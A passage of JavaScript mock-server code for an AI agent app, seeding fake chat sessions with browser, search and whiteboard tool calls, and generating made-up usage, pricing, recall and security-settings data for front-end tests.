      ...R(id, 'browser', fail ? `Element [${n % 9 + 1}] is no longer on the page.` : `${clicked}${pageTitleOf(url)} — ${url}\n[1] link "Next page"`, { is_error: fail }),
      ...(fail ? {} : { details: { tab: tabKey, board_id: null, url, title: pageTitleOf(url), action, popup: false, shot: blank ? blankShot() : pageShot(url) } }),
      ts: at(ms),
    });
  };
  const search = (query, ms) => {
    const id = `call_s${++n}`;
    items.push({ ...A(CALL(id, 'web_search', { query })), ts: at(300) });
    items.push({ ...R(id, 'web_search', `1. ${query} — shop.example.com\n2. ${query} review — reviews.example.org`), ts: at(ms) });
  };
  items.push({ ...U('Find me a quiet e-reader under €200 and compare the best three.'), ts: at(0) });
  // Run one: 13 steps, about 14 s, one failed; the last page hasn't drawn yet (white).
  search('quiet e-reader under 200 euro', 1400);
  for (let i = 0; i < 11; i++) browse(i === 0 ? 'open' : 'click', `https://shop.example.com/readers/${i}`, 1050, { fail: i === 6 });
  browse('click', 'https://shop.example.com/readers/compare', 1050, { blank: true });
  items.push({ ...A('I found three that fit. The Kobo Clara is the quietest; the other two are close behind. Want the details?'), ts: at(2000) });
  items.push({ ...U('Yes: check reviews and prices in three shops.'), ts: at(60_000) });
  // Run two: 30 steps, about 2 minutes, five failed; the last browser step can be watched.
  for (let i = 0; i < 30; i++) {
    if (i % 6 === 2) search(`e-reader review ${i}`, 4030);
    else browse(i % 5 === 1 ? 'open' : 'click', `https://reviews.example.org/page/${i}`, 4030, { fail: i % 6 === 4 });
  }
  items.push({ ...A('Prices and reviews are in. The Kobo Clara is €149 at two shops and has the best reviews for quiet page turns.'), ts: at(2500) });
  const rec = seedSession({
    id: `ses_${hex(6)}`, title: 'Compare e-readers', bot_id: SCOUT, model: scout?.model ?? { provider: 'anthropic', model: 'claude-haiku-5' },
    permission: scout?.permission ?? 'read_only', cwd: HOME, created: t0, updated: ts, items,
  }, state.providers);
  AGENT_TABS.get(tabKey).session_id = rec.info.id;
  state.sessions.set(rec.info.id, rec);
  emitSession(rec);
  return rec.info;
}

/**
 * POST /__mock/visual-chat { count?, kinds? }: a finished chat whose agent drew `count` visuals in the chat (history,
 * as stored: each a `whiteboard` call whose result says `inline`), cycling through `kinds` (VISUALS names).
 * With `study`: one board placed by the answer; `html` (or the page of VISUALS `kind`) / `title` replace its page and
 * name, and `{board}` in `answer` becomes its id (a fence of your own placing it, with prose after it). `step`: it read
 * a file before it drew.
 * `more`: [question, answer] pairs said after all that (later rows a figure must never hide or move).
 */
function seedVisualChat({ count = 6, kinds = ['compare', 'line', 'kpi', 'notes', 'picture'], study = false, altitude = false, step = false, claude = false, legacy = false, answer, html: page, title: name, kind, more = [] } = {}) {
  const t0 = now() - 30 * MIN;
  const id = `ses_${hex(6)}`;
  const items = [];
  if (study || altitude) {
    const title = name ?? (altitude ? 'Altitude dial' : 'Session plan');
    const html = page ?? (kind ? VISUALS[kind](1).content.html : altitude ? dial : studyDiagram);
    const board = { id: `wb_${hex(7)}`, session_id: id, title, content: { type: 'html', html }, version: 1, created_at: t0, updated_at: t0, by_user: false };
    state.boards.set(board.id, board);
    broadcast({ type: 'board_updated', board });
    const shown = boardShown(board, 'none');
    if (legacy) delete shown.details.board.inline;
    items.push(U(altitude ? 'Show me how to read an altitude dial.' : studyQuestion));
    if (step) items.push(A(CALL('call_look', 'read', { path: 'notes/altitude.md' })), R('call_look', 'read', 'The long hand shows hundreds of feet.'));
    items.push(A(...(altitude ? ['I’ll use a small interactive dial.'] : []), CALL('call_study', 'whiteboard', { action: 'show', title, html })), R('call_study', 'whiteboard', shown.text, { details: shown.details }));
    items.push(A(answer ? answer.replaceAll('{board}', board.id) : (altitude ? dialAnswer(board.id) : studyAnswer)));
    count = 0;
  }
  for (let i = 0; i < count; i++) {
    const name = kinds[i % kinds.length];
    const v = VISUALS[name](1);
    const board = { id: `wb_${hex(7)}`, session_id: id, title: `${v.title} ${i + 1}`, content: v.content, version: 1, created_at: t0 + i * MIN, updated_at: t0 + i * MIN, by_user: false };
    state.boards.set(board.id, board);
    // As the server does when a board is made: connected devices hear of it.
    broadcast({ type: 'board_updated', board });
    const call = `call_v${i + 1}`;
    const args = { action: 'show', title: board.title, ...(v.content.type === 'html' ? { html: '<!-- visual -->' } : v.content.type === 'markdown' ? { markdown: v.content.markdown } : { image_path: 'art/visual.png' }) };
    items.push(U(`Show me number ${i + 1}.`));
    items.push(A(v.intro, CALL(call, 'whiteboard', args)));
    items.push(R(call, 'whiteboard', boardShown(board, 'none').text, { details: boardShown(board, 'none').details }));
    items.push(A(v.outro));
  }
  for (const [q, a] of more) items.push(U(String(q)), A(String(a)));
  const rec = seedSession({ id, title: altitude ? 'Reading an altitude dial' : study ? 'Weekly choir plan' : 'Charts and numbers', model: claude ? { provider: 'claude-code', model: 'sonnet' } : undefined, created: t0, updated: now() - MIN, items }, state.providers);
  state.sessions.set(rec.info.id, rec);
  emitSession(rec);
  return { session: rec.info, boards: [...state.boards.values()].filter((b) => b.session_id === id).map((b) => b.id) };
}

/** The `browser` tool: the agent looks at a page in a background tab; a tile only when shown or handed over. */
async function scenarioBrowse(t, text, rec) {
  const m = /\b((?:https?:\/\/)?(?:[a-z0-9-]+\.)+[a-z]{2,}(?:\/[^\s]*)?)/i.exec(text);
  const url = m ? (/^https?:/i.test(m[1]) ? m[1] : `https://${m[1]}`).replace(/[.,!?]+$/, '') : 'https://example.com/';
  const signIn = /\b(sign|log)\s*(in|into|on)\b/i.test(text);
  const showMe = !signIn && /\b(show me|let me see|so i can see)\b/i.test(text);
  let tab = null;
  await t.step({
    thinking: 'Open it in a background tab of my own.',
    text: showMe ? undefined : "I'll have a look at it.",
    calls: [{
      name: 'browser', args: { action: 'open', url },
      exec: {
        duration: 400,
        run: async () => {
          tab = agentTab(rec.info.id, url);
          return { text: `Opened background tab \`${tab.key}\`.\n${pageTitleOf(url)} — ${url}\n[1] link "Next page"\n[2] textbox "Search"\n[3] button "Continue"`, details: stepDetails(tab, 'open') };
        },
      },
    }],
  });
  if (signIn) {
    const reason = `Sign in to ${pageTitleOf(url)} (there is no stored login for it)`;
    let board = null;
    const [r] = await t.step({
      thinking: 'There is no stored login for this site: hand it to the user and wait.',
      text: 'You need to sign in yourself; it is on your screen now.',
      calls: [{
        name: 'browser', args: { action: 'needs_user', tab: tab?.key, reason },
        exec: {
          duration: 200,
          run: async (turn, _call, rt) => {
            board = showBoard(rec.info.id, { title: pageTitleOf(agentUrl(tab)), content: { type: 'url', url: agentUrl(tab) } }, 'none');
            adoptTab(tab, board);
            turn.toolOutput(rt, `Waiting for the user: ${reason}\n`);
            const ans = await askBoard(rec.info.id, { id: board.id, prompt: reason, input: { type: 'confirm' } }, turn);
            if (ans === WROTE) return { text: REPLIED_IN_CHAT, details: stepDetails(tab, 'needs_user'), gave_way: true };
            const done = ans?.type === 'confirm' && ans.yes;
            return {
              text: ans?.type === 'cancel' ? 'The user declined this.' : done ? `The user is done.\n${pageTitleOf(agentUrl(tab))} — ${agentUrl(tab)}` : "The user couldn't do it.",
              details: stepDetails(tab, 'needs_user'),
            };
          },
        },
      }],
    });
    await t.step({ thinking: 'Carry on.', text: /done/.test(r?.text ?? '') ? "Thanks, you're signed in. I'll carry on in the background." : "No problem, I'll leave it there." });
    return;
  }
  if (showMe) {
    await t.step({
      thinking: 'The user asked to see it: put it on screen.',
      calls: [{
        name: 'browser', args: { action: 'show', tab: tab?.key, reason: 'You asked to see it' },
        exec: {
          duration: 250,
          run: async () => {
            const title = /^https?:\/\/example\.com\/?$/.test(url) ? 'Example Domain' : url.includes('trails.example.com') ? 'A walk around the lake' : pageTitleOf(agentUrl(tab));
            const board = showBoard(rec.info.id, { title, content: { type: 'url', url: agentUrl(tab) } }, 'none');
            adoptTab(tab, board);
            return { text: `Tab \`${board.id}\` is in the chat.`, details: stepDetails(tab, 'show') };
          },
        },
      }],
    });
    if (url.includes('trails.example.com')) await t.step({ text: 'The guide puts the loop at **8 kilometres**. Allow two to three hours.' });
    return;
  }
  await t.step({
    thinking: 'See what is on the page.',
    calls: [{
      name: 'browser', args: { action: 'snapshot' },
      exec: { duration: 300, run: async () => ({ text: `${pageTitleOf(agentUrl(tab))} — ${agentUrl(tab)}\n[1] link "Next page"\n[2] textbox "Search"\n[3] button "Continue"`, details: stepDetails(tab, 'snapshot') }) },
    }],
  });
  await t.step({
    thinking: 'Follow the link.',
    calls: [{
      name: 'browser', args: { action: 'click', ref: '1', text: 'Next page' },
      exec: {
        duration: 300,
        run: async () => {
          agentGo(tab, agentUrl(tab).replace(/\/?$/, '/next'));
          return { text: `Clicked link "Next page" [1].\nPage: ${agentUrl(tab)}`, details: stepDetails(tab, 'click') };
        },
      },
    }],
  });
  await t.step({ thinking: 'Report.', text: `I had a look at ${url.replace(/^https?:\/\//, '')} in the background and followed its first link. Tap Watch on a step to see the page live.` });
}
SCENARIOS.unshift([/\b(go to|browse|visit|show me|sign in to|log in to|log into)\s+(https?:\/\/)?([a-z0-9-]+\.)+[a-z]{2,}|\bin the browser\b|\bopen (https?:\/\/)?([a-z0-9-]+\.)+[a-z]{2,}/i, scenarioBrowse]);
// ─── end of the remote browser ───────────────────────────────────────────────

// ─── usage stats, bots, recall ───────────────────────────────────────────────
// For Settings → Usage and the sidebar's Notes tab. Added only where the mock doesn't
// already answer the method.
//
// `get_usage { from?, to?, utc_offsets? }` → UsageReport: a made-up but stable history (the
// same day always has the same numbers): Sonnet and Haiku with list prices,
// two local models without (cost unknown), every kind of request.
// `mock_agent_note { session_id?, title, content }` → Note: a note an agent
// wrote (by_user: false), as the `note` tool would (for the Notes tab's tests).
const PANELS_MODELS = [
  { provider: 'anthropic', model: 'claude-sonnet-5-5', weight: 1, price: { input: 3, output: 15, cache_read: 0.3, cache_write: 3.75 } },
  { provider: 'local', model: 'qwen3-32b', weight: 0.8 },
  { provider: 'anthropic', model: 'claude-haiku-5', weight: 0.45, price: { input: 1, output: 5, cache_read: 0.1, cache_write: 1.25 } },
  { provider: 'local', model: 'gemma-4-12b', weight: 0.25 },
];
const PANELS_KINDS = [['chat', 1], ['subagent', 0.35], ['memory', 0.12], ['title', 0.05], ['compaction', 0.08], ['job', 0.18]];
const panelsDay = (t) => {
  const d = new Date(t);
  return `${d.getFullYear()}-${String(d.getMonth() + 1).padStart(2, '0')}-${String(d.getDate()).padStart(2, '0')}`;
};
/**
 * The asking device's day for instant `t` (usage.rs / store.rs `usage_groups`): `utc_offsets` is its
 * offset from UTC (minutes east) from each instant on, oldest first, the first also standing for
 * everything before it; without them (older apps) the server's own time zone (here: the mock's).
 */
const usageDay = (t, offsets) => {
  if (!Array.isArray(offsets) || !offsets.length) return panelsDay(t);
  let min = offsets[0].minutes;
  for (const o of offsets) if (t >= o.since) min = o.minutes;
  return new Date(t + min * 60_000).toISOString().slice(0, 10);
};
const usageHour = (t, offsets) => {
  let min = offsets.length ? offsets[0].minutes : -new Date(t).getTimezoneOffset();
  for (const o of offsets) if (t >= o.since) min = o.minutes;
  return new Date(t + min * 60_000).toISOString().slice(0, 13).replace('T', ' ');
};
/** `get_usage`'s `utc_offsets`, checked as the server does (≤ 400, ±18 h, oldest first). */
const usageOffsets = (p) => {
  const o = p.utc_offsets ?? [];
  if (!Array.isArray(o) || o.length > 400 || o.some((x) => !Number.isInteger(x?.minutes) || Math.abs(x.minutes) > 18 * 60 || !Number.isFinite(x?.since))) throw badRequest('`utc_offsets`: offsets are minutes from UTC, at most 18 hours');
  if (o.some((x, i) => i && x.since < o[i - 1].since)) throw badRequest('`utc_offsets`: oldest first');
  return o;
};
/**
 * Model requests at an exact instant (`POST /__mock/usage-row { ts, provider?, model?, kind?, input?, output? }`),
 * counted on the asking device's day like the server's own records (tests of days across midnight).
 */
function usageRowsIn(from, to) {
  return (state.usageRows ?? []).filter((r) => r.ts >= from && r.ts <= to);
}
/** A stable pseudo-random number in [0, 1) for a string. */
const panelsRand = (key) => {
  let h = 2166136261;
  for (const c of key) h = Math.imul(h ^ c.charCodeAt(0), 16777619);
  return ((h >>> 0) % 100000) / 100000;
};
const panelsZero = () => ({ requests: 0, input: 0, output: 0, cache_read: 0, cache_write: 0 });
function panelsAdd(into, u) {
  for (const k of ['requests', 'input', 'output', 'cache_read', 'cache_write']) into[k] += u[k];
  if (u.cost_usd != null) into.cost_usd = (into.cost_usd ?? 0) + u.cost_usd;
}
/** One model's usage for one kind on one day (zero on quiet days). */
function panelsCell(day, m, kind, kw) {
  const quiet = panelsRand(`${day}:quiet`) < 0.12;
  const r = panelsRand(`${day}:${m.model}:${kind}`);
  const busy = 0.4 + panelsRand(`${day}:busy`) * 1.6;
  const requests = quiet ? 0 : Math.round(r * 40 * m.weight * kw * busy);
  if (!requests) return null;
  const input = Math.round(requests * (1800 + r * 5200));
  const output = Math.round(requests * (240 + r * 900));
  const cache_read = m.provider === 'anthropic' ? Math.round(input * (2 + r * 4)) : 0;
  const cache_write = m.provider === 'anthropic' ? Math.round(input * 0.3) : 0;
  const u = { requests, input, output, cache_read, cache_write };
  if (m.price) u.cost_usd = (input * m.price.input + output * m.price.output + cache_read * m.price.cache_read + cache_write * m.price.cache_write) / 1e6;
  return u;
}
function panelsUsage(p) {
  const to = Number.isFinite(Number(p.to)) && p.to != null ? Number(p.to) : now();
  const from = Number.isFinite(Number(p.from)) && p.from != null ? Number(p.from) : to - 30 * DAY;
  const offsets = usageOffsets(p);
  // History starts 75 days ago; today counts up to now.
  const first = new Date(now() - 75 * DAY);
  first.setHours(0, 0, 0, 0);
  const total = panelsZero();
  const byModel = new Map();
  const byKind = new Map();
  const byDay = [];
  for (let t = Math.max(from, first.getTime()); t <= to; t += DAY) {
    // Each made-up day is the device's (its noon, so summer time's hour can't skip or repeat one).
    const day = usageDay(Math.min(t + DAY / 2, to), offsets);
    if (byDay.length && byDay[byDay.length - 1].day === day) continue;
    const dayTotal = panelsZero();
    const dayModels = new Map();
    for (const m of PANELS_MODELS) {
      for (const [kind, kw] of PANELS_KINDS) {
        const u = panelsCell(day, m, kind, kw);
        if (!u) continue;
        const key = `${m.provider}/${m.model}`;
        if (!dayModels.has(key)) dayModels.set(key, { provider: m.provider, model: m.model, totals: panelsZero() });
        if (!byModel.has(key)) byModel.set(key, { provider: m.provider, model: m.model, totals: panelsZero() });
        if (!byKind.has(kind)) byKind.set(kind, { kind, totals: panelsZero() });
        for (const into of [dayTotal, dayModels.get(key).totals, byModel.get(key).totals, byKind.get(kind).totals, total]) panelsAdd(into, u);
      }
    }
    if (dayTotal.requests) byDay.push({ day, totals: dayTotal, models: [...dayModels.values()] });
  }
  const byUse = (a, b) => b.totals.input + b.totals.output - (a.totals.input + a.totals.output);
  return { from, to, total, by_model: [...byModel.values()].sort(byUse), by_kind: [...byKind.values()].sort(byUse), by_day: byDay };
}
for (const [name, fn] of Object.entries({
  get_usage: (p) => panelsUsage(p),
  mock_agent_note: (p) => {
    const sid = p.session_id ?? [...state.sessions.values()].map((r) => r.info)
      .filter((i) => !i.private && !i.archived && i.kind === 'chat').sort((a, b) => b.updated_at - a.updated_at)[0]?.id;
    return saveNote({ id: null, title: p.title ?? 'Notes from the agent', content: p.content ?? '', session_id: sid, by_user: false });
  },
  // NOTES: an agent changes a note (as the `note` tool's edit/append/update would): `{ id, session_id?, content? |
  // find + replace | append }` → Note (agent_edit: true).
  mock_agent_edit: (p) => {
    const old = state.notes.get(String(p.id));
    if (!old) throw notFound(`no note \`${p.id}\``);
    let content = old.content;
    if (p.content != null) content = String(p.content);
    else if (p.find != null) {
      if (!content.includes(String(p.find))) throw badRequest('`find` isn\'t in the note');
      content = content.replace(String(p.find), String(p.replace ?? ''));
    } else if (p.append != null) content = `${content.replace(/\s+$/, '')}${content.trim() ? '\n\n' : ''}${String(p.append).trim()}`;
    const sid = p.session_id ?? old.session_id ?? [...state.sessions.values()].map((r) => r.info).filter((i) => !i.private && i.kind === 'chat')[0]?.id;
    return saveNote({ id: old.id, title: p.title ?? old.title, content, base_version: old.version, session_id: sid, by_user: false });
  },
  // NOTES: a slow link for get_note / save_note answers (the broadcast still goes out at once).
  mock_note_latency: (p) => {
    noteLatency = Math.max(0, Math.min(10_000, Number(p.ms) || 0));
    return null;
  },
  mock_mosaics_latency: (p) => {
    mosaicsLatency = Math.max(0, Math.min(10_000, Number(p.ms) || 0));
    return null;
  },
})) if (!Object.hasOwn(handlers, name)) handlers[name] = fn;

// ── bot knowledge and conversation starters survive save_bot;
// `recall` with structured results ("recall …" / "remember when …").
// Bots' `knowledge` (note ids) and `starters` (strings) are kept as sent.
{
  const saveBot = handlers.save_bot;
  handlers.save_bot = (p, conn) => {
    const b = p?.bot ?? {};
    const extra = {
      // Mosaic portraits (`m:<id>`) as the real server keeps them (the mock's avatarOf cuts to 2 characters).
      avatar: typeof b.avatar === 'string' && /^m:[a-z0-9-]{1,30}$/.test(b.avatar) ? b.avatar : undefined,
      knowledge: Array.isArray(b.knowledge) ? [...new Set(b.knowledge.map(String))] : undefined,
      starters: Array.isArray(b.starters) ? b.starters.map((x) => String(x).trim()).filter(Boolean).slice(0, 4) : undefined,
    };
    const bot = saveBot(p, conn);
    let changed = false;
    for (const [k, v] of Object.entries(extra)) if (v !== undefined && JSON.stringify(bot[k]) !== JSON.stringify(v)) { bot[k] = v; changed = true; }
    if (!Array.isArray(bot.knowledge)) { bot.knowledge = []; changed = true; }
    if (changed) broadcast({ type: 'bot_updated', bot });
    return bot;
  };
  const list = handlers.list_bots;
  handlers.list_bots = (p, conn) => list(p, conn).map((b) => ({ knowledge: [], ...b }));
}
function mayRecallChat(caller, speaker, target) {
  const bot = botById(speaker ?? caller.bot_id);
  let info = target;
  for (let depth = 0; info && depth <= 8; depth++) {
    if (info.private || info.internal) return false;
    if (info.kind === 'subagent' && info.parent_id) {
      info = state.sessions.get(info.parent_id)?.info;
      continue;
    }
    return caller.id === target.id || !bot || (bot.read_other_chats ?? !bot.own_memory)
      || info.bot_id === bot.id || (info.kind === 'channel' && info.members.includes(bot.id));
  }
  return false;
}
/** Past messages matching words of `query` (readable chats, newest first). */
function botsRecallHits(query, turn, limit = 6) {
  const words = String(query).toLowerCase().split(/\W+/).filter((w) => w.length > 2);
  const hits = [];
  for (const rec of state.sessions.values()) {
    if (!mayRecallChat(turn.rec.info, turn.speaker, rec.info)) continue;
    for (const e of rec.entries) {
      const text = e.kind === 'user' || e.kind === 'assistant' ? (e.content ?? []).filter((c) => c.type === 'text').map((c) => c.text).join(' ') : '';
      if (!text || !words.some((w) => text.toLowerCase().includes(w))) continue;
      const i = Math.max(0, text.toLowerCase().indexOf(words.find((w) => text.toLowerCase().includes(w))) - 60);
      hits.push({ session_id: rec.info.id, session_title: rec.info.title || 'Untitled chat', seq: e.seq, ts: e.ts, snippet: (i ? '…' : '') + text.slice(i, i + 160).replace(/\s+/g, ' ') + (text.length > i + 160 ? '…' : '') });
    }
  }
  return hits.sort((a, b) => b.ts - a.ts).slice(0, limit);
}
async function scenarioRecall(t, text) {
  const query = (text.match(/(?:recall|remember when|what did we (?:say|decide) about)\s+(.*)/i)?.[1] ?? text).replace(/[?.!]+$/, '').trim() || text;
  const hits = botsRecallHits(query, t);
  const day = (ts) => new Date(ts).toISOString().slice(0, 10);
  const out = hits.length
    ? hits.map((h) => `seq ${h.seq} [${h.session_title} · ${day(h.ts)} · ${h.session_id}]: ${h.snippet}`).join('\n') + '\n(use seq=N to read an item in full, around=N for its neighbours)'
    : 'No matches.';
  await t.step({
    thinking: 'Look back through past chats for this.',
    text: 'Let me look back through our chats.',
    calls: [{ name: 'recall', args: { query, scope: 'all' }, exec: { duration: 350, text: out, details: { recall: { query, scope: 'all', hits } } } }],
  });
  await t.step({
    thinking: 'Summarize what came up, with where it came from.',
    text: hits.length ? `I found ${hits.length} earlier mention${hits.length === 1 ? '' : 's'}; the most recent is in “${hits[0].session_title}”.` : "I couldn't find anything about that in our past chats.",
  });
}
SCENARIOS.unshift([/\b(recall|remember when|what did we (?:say|decide) about)\b/i, scenarioRecall]);
// `mock_recall_lazy { phase: seed|stream|call|result }`: a persisted synthetic recall turn.
handlers.mock_recall_lazy = (p = {}) => recallLazyFixture(p.phase ?? 'seed', { createSession, addEntry, emitSession, broadcast, state, Turn, U, A, R, CALL, zeroUsage });
// The server's browser, as Settings → Web & voice shows it (`get_browser` / `set_browser { enabled, headless, quality }`).
// `mock_browser_speed { speed }` plays a server that draws pages this many sharp frames a second;
// `mock_browser_memory { ram }` one with little memory (its browser off until turned on; `ram: null` undoes it).
{
  const browser = { found: true, path: '/usr/bin/chromium', name: 'Chromium', running: false, headless: true, tabs: 0, quality: 'auto', speed: 60 };
  if (!Object.hasOwn(handlers, 'get_browser')) handlers.get_browser = () => ({ ...browser, quality: state.legacySettings ? undefined : browser.quality });
  if (!Object.hasOwn(handlers, 'set_browser')) handlers.set_browser = (p) => {
    if (typeof p.enabled === 'boolean') {
      if (p.enabled) delete browser.enabled;
      else browser.enabled = false;
    }
    if (typeof p.headless === 'boolean') browser.headless = p.headless;
    if (['auto', 'sharp', 'smooth'].includes(p.quality)) browser.quality = p.quality;
    if (Array.isArray(p.private_sites)) {
      if (p.private_sites.length > 128 || p.private_sites.some((s) => { try { return new URL(s).origin !== s || !/^https?:/.test(s); } catch { return true; } })) throw { code: 'invalid_request', message: 'Use exact web origins without paths.' };
      browser.private_sites = [...p.private_sites];
    }
    return { ...browser };
  };
  if (!Object.hasOwn(handlers, 'mock_browser_speed')) handlers.mock_browser_speed = (p) => {
    browser.speed = typeof p.speed === 'number' ? p.speed : null;
    return { ...browser };
  };
  if (!Object.hasOwn(handlers, 'mock_browser_memory')) handlers.mock_browser_memory = (p) => {
    if (typeof p.ram === 'number') {
      browser.low_memory = p.ram;
      browser.enabled = false;
    } else {
      delete browser.low_memory;
      delete browser.enabled;
    }
    return { ...browser };
  };
}
// ─── end of usage stats, bots, recall ────────────────────────────────────────

// ─── security, usage pricing, passwords typed in chat ───────────────────────
// Settings → Privacy & safety: `get_security` → SecurityInfo; `set_security { sandbox?, folders?, ask_outside?,
// redact_patterns?, save_secrets_from_chat?, default_permission? }` → SecurityInfo. `default_permission` (the
// freedom new chats get on every device) is left out until a device sets it; new chats without a bot start with it. `mock_security { status?, complete?, hint?, windows? }`
// plays another kernel (tests): e.g. "partial (…)", complete: false and a hint with a `command`.
// Settings → Usage: `get_usage` (replacing the one above) also reports `api_cost_usd`
// (list prices for every request, subscriptions included; `cost_usd` stays what is billed per token), each
// model's `billing`/`price`/`price_source`, `unpriced` ("provider/model" without a price, never local servers)
// and `subscriptions` (plan, `period_usd`, requests, `api_cost_usd`). ChatGPT (openai-codex, a subscription)
// and an unpriced OpenRouter model join the history. `set_subscription { provider, plan?, monthly_usd? }`
// (both absent: forget the plan) and `set_model_price { provider, model, price? }` → null.
// Chats: `send` saves known API key formats as secrets, keeps `$NAME` in the stored message and adds the
// server's info notice after it ("Saved to Passwords & keys: NAME (what). It was taken out of your message;
// …"). With `secret_saving` "ask" or "chat_only" (engine/security.rs) a new one is kept for that chat alone
// (`SecretInfo.chat`) and the notice is "Kept for this chat only: …", or with "ask" one card notice each
// ("Save to Passwords & keys? NAME (what) was taken out of your message and is kept for this chat only until
// you decide; …"); a value stored already becomes its name ("Your message held the stored secret $NAME; …").
// `decide_chat_secret { session_id, name, choice: save | chat_only | forget }` → null answers a card: the
// secret is saved (any chat), kept, or deleted, and the card's notice is rewritten (`entries_changed`).
// `delete_secret` on a kept one is `forget`; deleting the chat deletes what it kept.
// `mock_secret_notice { session_id, name? }` saves a login the way the agent's `save_secret` tool does:
// its values leave the stored chat (`entries_changed`) and the same kind of notice follows.
const SETTINGS_MODELS = [
  { provider: 'openai-codex', model: 'gpt-5.5', weight: 2.4, price: { input: 2.5, output: 15, cache_read: 0.25 }, billing: 'subscription' },
  { provider: 'openrouter', model: 'mistralai/mistral-small-3.2', weight: 0.15, billing: 'api' },
];
const settingsBilling = (m) => m.billing ?? (m.provider === 'local' ? 'local' : 'api');
const SETTINGS_PROTECTED = [`${HOME}/.local/share/tessera`, `${HOME}/.config/tessera`, `${HOME}/.local/share/dev.tessera.app`, '/run/user/1000'];
function settingsState() {
  state.appSettings ??= {
    security: { sandbox: 'auto', folders: [], ask_outside: true, redact_patterns: true, require_e2ee: true, save_secrets_from_chat: true, secret_saving: 'auto', secret_machines: 'off', secret_machines_picked: [], bot_handoff: 'on' },
    kernel: { status: 'on (namespaces + Landlock)', complete: true, hint: null },
    subs: new Map([
      ['openai-codex', { label: 'ChatGPT (subscription)', plan: null, monthly_usd: null }],
      ['claude-code', { label: 'Claude (your subscription, via Claude Code)', plan: null, monthly_usd: null }],
    ]),
    prices: new Map(), // "provider/model" → the user's price
    accountPlans: new Map(), // provider → next plan returned by a passive account check
    planChecked: new Map(),
    planChecks: new Map(),
    // USAGE: plans' limits as their providers last reported them (`mock_plan_limits` sets them).
    credits: new Map(),
    limits: new Map([
      ['openai-codex', [
        { window: 'five_hour', label: '5-hour limit', used_percent: 42, resets_at: now() + 130 * 60_000, updated_at: now() - 12 * 60_000 },
        { window: 'weekly', label: 'Weekly limit', used_percent: 18, resets_at: now() + 3 * DAY + 5 * 3_600_000, updated_at: now() - 12 * 60_000 },
      ]],
    ]),
  };
  return state.appSettings;
}
/** Only windows that have not expired since the provider last reported them. */
function settingsLimits(provider) {
  const t = now();
  return (settingsState().limits.get(provider) ?? []).filter((l) => l.resets_at != null ? l.resets_at > t : t - l.updated_at < 7 * DAY).map((l) => ({ ...l }));
}
function recheckAccountPlans() {
  const s = settingsState();
  for (const [id, raw] of s.accountPlans) {
    const prov = state.providers.find(p => p.id === id);
    if (!prov?.authenticated || now() - (s.planChecked.get(id) ?? -Infinity) < 10 * 60_000) continue;
    s.planChecked.set(id, now());
    s.planChecks.set(id, (s.planChecks.get(id) ?? 0) + 1);
    const plans = prov.kind === 'openai_codex'
      ? { free: ['Free', 0], plus: ['Plus', 20], pro: ['Pro', 200], business: ['Business', 30], team: ['Business', 30], enterprise: ['Enterprise', null] }
      : { pro: ['Pro', 20], max: ['Max', 100], ultra: ['Ultra', 200], max_5x: ['Max', 100], max_20x: ['Ultra', 200], default_claude_max_5x: ['Max', 100], default_claude_max_20x: ['Ultra', 200], team: ['Team', 30] };
    const known = plans[raw];
    if (!known) continue;
    const sub = s.subs.get(id) ?? { label: prov.name };
    const [plan, usd] = known, previous = sub.detected_plan ?? sub.plan;
    if (previous && previous !== plan) {
      (sub.plan_changes ??= []).push(`${prov.kind === 'openai_codex' ? 'ChatGPT' : 'Claude'} plan changed from ${previous} to ${plan} on ${new Date(now()).toISOString().slice(0, 10)}`);
      sub.plan_changes = sub.plan_changes.slice(-12);
    }
    if (sub.monthly_usd == null || (sub.auto_monthly_usd != null && sub.monthly_usd === sub.auto_monthly_usd)) sub.monthly_usd = sub.auto_monthly_usd = usd;
    const changed = sub.detected_plan !== plan;
    sub.plan = sub.detected_plan = plan;
    s.subs.set(id, sub);
    if (changed) broadcast({ type: 'providers_changed' });
  }
}
function settingsSecurity() {
  const { security: s, kernel: k } = settingsState();
  // A Windows server (no sandbox there): new chats ask first until a device chooses (config.rs shared_permission).
  const shared = s.default_permission ?? (k.windows ? 'ask' : undefined);
  return {
    ...s, ...(shared ? { default_permission: shared } : {}), folders: s.folders.map((f) => ({ ...f })), secret_machines_picked: [...s.secret_machines_picked], sandbox_status: k.status, sandbox_complete: k.complete,
    ...(k.hint && !k.complete ? { sandbox_hint: k.hint } : {}), protected: [...SETTINGS_PROTECTED],
  };
}
// A catalog model injected by the usage tests, without adding generated history.
const USAGE_FIXTURE_MODELS = [
  { provider: 'openai-codex', model: 'gpt-6.2-astra', billing: 'subscription', price: { input: 8, output: 40, cache_read: 0.4, cache_write: 10 }, fastPrice: { input: 16, output: 80, cache_read: 0.8, cache_write: 20 } },
  { provider: 'openai-codex', model: 'gpt-fixture-standard', billing: 'subscription', price: { input: 3, output: 12 } },
];
const settingsPrice = (m) => settingsState().prices.get(`${m.provider}/${m.model}`) ?? m.price ?? null;
/** One model's usage for a kind on a day, priced: billed only when paid per token. */
function settingsCell(day, m, kind, kw) {
  const u = panelsCell(day, { ...m, price: undefined }, kind, kw);
  if (u && settingsBilling(m) === 'subscription') u.cache_read = u.input * 120; // agents reread their context: a heavy month runs to billions of tokens
  const price = u && settingsPrice(m);
  if (price) {
    u.api_cost_usd = (u.input * price.input + u.output * price.output + u.cache_read * (price.cache_read ?? price.input) + u.cache_write * (price.cache_write ?? price.input)) / 1e6;
    if (settingsBilling(m) !== 'subscription') u.cost_usd = u.api_cost_usd;
  }
  return u;
}
function settingsAdd(into, u) {
  panelsAdd(into, u);
  if (u.api_cost_usd != null) into.api_cost_usd = (into.api_cost_usd ?? 0) + u.api_cost_usd;
  if (u.api_fast_price_fallback) into.api_fast_price_fallback = true;
  if (u.cost_fast_price_fallback) into.cost_fast_price_fallback = true;
}
function settingsUsage(p) {
  const to = Number.isFinite(Number(p.to)) && p.to != null ? Number(p.to) : now();
  const from = Number.isFinite(Number(p.from)) && p.from != null ? Number(p.from) : to - 30 * DAY;
  const offsets = usageOffsets(p);
  const first = new Date(now() - 75 * DAY);
  first.setHours(0, 0, 0, 0);
  const models = [...PANELS_MODELS, ...SETTINGS_MODELS];
  const total = panelsZero();
  const byModel = new Map();
  const byKind = new Map();
  const byDay = [];
  for (let t = Math.max(from, first.getTime()); t <= to && !state.usageRowsOnly; t += DAY) {
    // Each made-up day is the device's (its noon, so summer time's hour can't skip or repeat one).
    const day = usageDay(Math.min(t + DAY / 2, to), offsets);
    if (byDay.length && byDay[byDay.length - 1].day === day) continue;
    const dayTotal = panelsZero();
    const dayModels = new Map();
    for (const m of models) {
      for (const [kind, kw] of PANELS_KINDS) {
